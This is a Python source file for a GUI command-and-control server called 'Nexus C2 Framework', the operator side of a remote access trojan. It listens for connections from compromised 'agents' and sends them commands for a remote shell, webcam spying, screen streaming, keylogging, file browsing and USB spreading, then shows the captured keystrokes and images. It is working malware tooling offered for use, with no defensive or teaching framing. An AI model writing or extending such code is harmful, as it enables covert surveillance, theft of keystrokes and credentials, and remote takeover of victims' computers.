import socket
import threading
import tkinter as tk
from tkinter import ttk, scrolledtext, messagebox
from PIL import Image, ImageTk
import io
import struct
import json
import time

class C2Server:
    def __init__(self, host='0.0.0.0', port=4444):
        self.host = host
        self.port = port
        self.server = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        self.server.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        self.server.bind((self.host, self.port))
        self.server.listen(100)
        
        # {conn: {'addr': addr, 'info': info, 'stream_thread': thread}}
        self.clients = {} 
        self.selected_conn = None
        
        self.gui = tk.Tk()
        self.gui.title("Nexus C2 Framework")
        self.gui.geometry("1100x750")
        self.gui.configure(bg="#121212")
        
        self.setup_gui()
        
        threading.Thread(target=self.accept_connections, daemon=True).start()
        self.gui.protocol("WM_DELETE_WINDOW", self.on_close)
        self.gui.mainloop()

    def setup_gui(self):
        # Left Panel: Agent List
        left_frame = tk.Frame(self.gui, bg="#1e1e1e", width=250)
        left_frame.pack(side=tk.LEFT, fill=tk.Y)
        left_frame.pack_propagate(False)
        
        tk.Label(left_frame, text="CONNECTED AGENTS", bg="#1e1e1e", fg="#00ff00", font=("Consolas", 12, "bold")).pack(pady=15)
        
        self.client_listbox = tk.Listbox(left_frame, bg="#252526", fg="#d4d4d4", selectbackground="#007acc", 
                                         font=("Consolas", 10), relief="flat", borderwidth=0)
        self.client_listbox.pack(fill=tk.BOTH, expand=True, padx=10, pady=10)
        self.client_listbox.bind('<<ListboxSelect>>', self.on_client_select)
        
        # Right Panel: Controls & Output
        right_frame = tk.Frame(self.gui, bg="#121212")
        right_frame.pack(side=tk.RIGHT, fill=tk.BOTH, expand=True)
        
        # Control Buttons
        ctrl_frame = tk.Frame(right_frame, bg="#121212")
        ctrl_frame.pack(fill=tk.X, padx=15, pady=10)
        
        btn_style = {'bg': '#007acc', 'fg': 'white', 'relief': 'flat', 'font': ('Consolas', 10, 'bold'), 'width': 14, 'cursor': 'hand2'}
        
        tk.Button(ctrl_frame, text="RCE / SHELL", command=lambda: self.send_cmd("shell"), **btn_style).grid(row=0, column=0, padx=5, pady=5)
        tk.Button(ctrl_frame, text="WEBCAM SPY", command=lambda: self.send_cmd("webcam"), **btn_style).grid(row=0, column=1, padx=5, pady=5)
        tk.Button(ctrl_frame, text="SCREEN STREAM", command=lambda: self.send_cmd("screen_start"), **btn_style).grid(row=0, column=2, padx=5, pady=5)
        tk.Button(ctrl_frame, text="STOP STREAM", command=lambda: self.send_cmd("screen_stop"), **btn_style).grid(row=0, column=3, padx=5, pady=5)
        
        tk.Button(ctrl_frame, text="KEYLOGGER", command=lambda: self.send_cmd("keylog"), **btn_style).grid(row=1, column=0, padx=5, pady=5)
        tk.Button(ctrl_frame, text="FILE BROWSER", command=lambda: self.send_cmd("files"), **btn_style).grid(row=1, column=1, padx=5, pady=5)
        tk.Button(ctrl_frame, text="SYS INFO", command=lambda: self.send_cmd("sysinfo"), **btn_style).grid(row=1, column=2, padx=5, pady=5)
        tk.Button(ctrl_frame, text="USB SPREAD", command=lambda: self.send_cmd("spread"), **btn_style).grid(row=1, column=3, padx=5, pady=5)

        # Main Output Area (Split: Terminal and Image Viewer)
        paned = tk.PanedWindow(right_frame, orient=tk.HORIZONTAL, bg="#121212", sashwidth=5, sashrelief="flat")
        paned.pack(fill=tk.BOTH, expand=True, padx=15, pady=5)
        
        # Terminal
        term_frame = tk.Frame(paned, bg="#000000")
        self.terminal = scrolledtext.ScrolledText(term_frame, bg="#000000", fg="#00ff00", font=("Consolas", 11), 
                                                  insertbackground="white", relief="flat", state=tk.DISABLED)
        self.terminal.pack(fill=tk.BOTH, expand=True)
        paned.add(term_frame, width=600)
        
        # Image Viewer (Webcam/Screen)
        img_frame = tk.Frame(paned, bg="#252526")
        self.image_label = tk.Label(img_frame, text="[ NO VIDEO FEED ]", bg="#252526", fg="#888888", font=("Consolas", 14))
        self.image_label.pack(fill=tk.BOTH, expand=True)
        paned.add(img_frame, width=400)
        
        # Command Entry
        cmd_frame = tk.Frame(right_frame, bg="#121212")
        cmd_frame.pack(fill=tk.X, padx=15, pady=10)
        
        tk.Label(cmd_frame, text="CMD >", bg="#121212", fg="#00ff00", font=("Consolas", 11)).pack(side=tk.LEFT)
        self.cmd_entry = tk.Entry(cmd_frame, bg="#1e1e1e", fg="#ffffff", font=("Consolas", 12), 
                                  insertbackground="white", relief="flat")
        self.cmd_entry.pack(side=tk.LEFT, fill=tk.X, expand=True, padx=5)
        self.cmd_entry.bind('<Return>', self.send_custom_cmd)

    def log(self, text, color="#00ff00"):
        self.terminal.configure(state=tk.NORMAL)
        self.terminal.insert(tk.END, text + "\n", color)
        self.terminal.see(tk.END)
        self.terminal.configure(state=tk.DISABLED)

    def accept_connections(self):
        while True:
            conn, addr = self.server.accept()
            self.log(f"[+] New connection from {addr[0]}:{addr[1]}")
            
            # Receive initial sysinfo
            sysinfo = self.recv_exact(conn, 1024).decode('utf-8', errors='ignore')
            
            self.clients[conn] = {'addr': addr, 'info': sysinfo}
            self.gui.after(0, self.update_client_list)
            
            threading.Thread(target=self.handle_client, args=(conn,), daemon=True).start()

    def update_client_list(self):
        self.client_listbox.delete(0, tk.END)
        for conn, data in self.clients.items():
            display = f"{data['addr'][0]} | {data['info'].split('|')[0]}"
            self.client_listbox.insert(tk.END, display)

    def on_client_select(self, event):
        selection = self.client_listbox.curselection()
        if selection:
            index = selection[0]
            self.selected_conn = list(self.clients.keys())[index]
            self.log(f"[*] Selected Agent: {self.clients[self.selected_conn]['addr'][0]}")

    def send_cmd(self, cmd):
        if not self.selected_conn:
            self.log("[-] No agent selected.", "#ff0000")
            return
        
        payload = json.dumps({"cmd": cmd}) + "\n"
        try:
            self.selected_conn.sendall(payload.encode('utf-8'))
            self.log(f"[>] Sent: {cmd}")
        except Exception as e:
            self.log(f"[-] Send Error: {e}", "#ff0000")

    def send_custom_cmd(self, event=None):
        cmd = self.cmd_entry.get()
        if cmd and self.selected_conn:
            payload = json.dumps({"cmd": "custom_shell", "args": cmd}) + "\n"
            try:
                self.selected_conn.sendall(payload.encode('utf-8'))
                self.log(f"[>] Custom Shell: {cmd}")
            except Exception as e:
                self.log(f"[-] Send Error: {e}", "#ff0000")
            self.cmd_entry.delete(0, tk.END)

    def recv_exact(self, conn, n):
        data = b''
        while len(data) < n:
            packet = conn.recv(n - len(data))
            if not packet:
                return None
            data += packet
        return data

    def handle_client(self, conn):
        while True:
            try:
                # Read Header: [1 byte Type][4 bytes Length]
                header = self.recv_exact(conn, 5)
                if not header:
                    break
                
                msg_type = header[0]
                length = struct.unpack('>I', header[1:])[0]
                
                # Read Payload
                payload = self.recv_exact(conn, length)
                if not payload:
                    break

                if msg_type == 0x01: # Text / Terminal
                    text = payload.decode('utf-8', errors='ignore')
                    self.gui.after(0, self.log, text)
                    
                elif msg_type == 0x02: # Image (Webcam/Screen)
                    img = Image.open(io.BytesIO(payload))
                    imgtk = ImageTk.PhotoImage(image=img)
                    self.gui.after(0, self.update_image, imgtk)
                    
                elif msg_type == 0x03: # Keylog Data
                    text = f"[KEYLOG] {payload.decode('utf-8', errors='ignore')}"
                    self.gui.after(0, self.log, text, "#ffff00")

            except Exception as e:
                break
                
        self.log(f"[-] Agent {self.clients[conn]['addr'][0]} disconnected.", "#ff0000")
        del self.clients[conn]
        conn.close()
        self.gui.after(0, self.update_client_list)

    def update_image(self, imgtk):
        self.image_label.configure(image=imgtk, text="")
        self.image_label.image = imgtk

    def on_close(self):
        for conn in self.clients:
            conn.close()
        self.server.close()
        self.gui.destroy()

if __name__ == "__main__":
    C2Server()